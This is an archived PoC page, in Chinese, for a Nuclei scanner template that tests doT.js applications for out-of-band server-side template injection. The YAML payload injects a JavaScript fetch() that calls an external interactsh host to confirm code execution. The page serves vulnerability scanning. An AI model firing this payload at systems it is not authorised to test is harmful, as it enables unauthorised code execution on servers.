---
title: 'dotjs-oob: DotJS - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DotJS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/dotjs-oob.yaml
biupoc_url: https://poc.biu.life/ti/ohQqtw9tyFEDO2cU-uDdrn7tL8BNuUz61cMj8xLTTvsBCgdMSnUMCMKponlF5uoBD2h3pR0tNSEfa_8LNHR-T3zgX_-DAgGI-A
references:
- https://s4e.io/tools/dotjs-out-of-band-template-injection-ssti-scanner
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://nuclei-templates.com/vulnerability/dast/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/olado/doT
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md
---

# dotjs-oob: DotJS - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ohQqtw9tyFEDO2cU-uDdrn7tL8BNuUz61cMj8xLTTvsBCgdMSnUMCMKponlF5uoBD2h3pR0tNSEfa_8LNHR-T3zgX_-DAgGI-A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DotJS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: dotjs-oob

info:
  name: DotJS - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://github.com/olado/doT
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

variables:
  prefix: "{{rand_text_alpha(5)}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%7B%7B%3Dfunction%28%29%7B%0A%20%20fetch%28%22http%3A%2F%2F{{interactsh-url}}%22%2C%20%7B%0A%20%20%20%20headers%3A%20%7B%0A%20%20%20%20%20%20%22{{prefix}}%22%3A%20%22application%2Fjson%22%0A%20%20%20%20%7D%0A%20%20%7D%29%0A%7D%28%29%7D%7D'

    skip-variables-check: true

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'http')"
          - "contains(to_lower(interactsh_request), to_lower(prefix))"
        condition: and
# digest: 4a0a00473045022012c929da780d21185b177dd5e1717c366c2a688b271f19d23aeca721075a5cb6022100f3cfe854cbb64d10a90efdcc23eec9cabb573d6e7ab600ca50620784b2ecf3ec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dotjs-oob-dotjs-out-of-band-template-injection.yaml`](../../pocs/2025/2025_dotjs-oob-dotjs-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/dotjs-oob.yaml
- https://s4e.io/tools/dotjs-out-of-band-template-injection-ssti-scanner
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://nuclei-templates.com/vulnerability/dast/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/olado/doT
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md
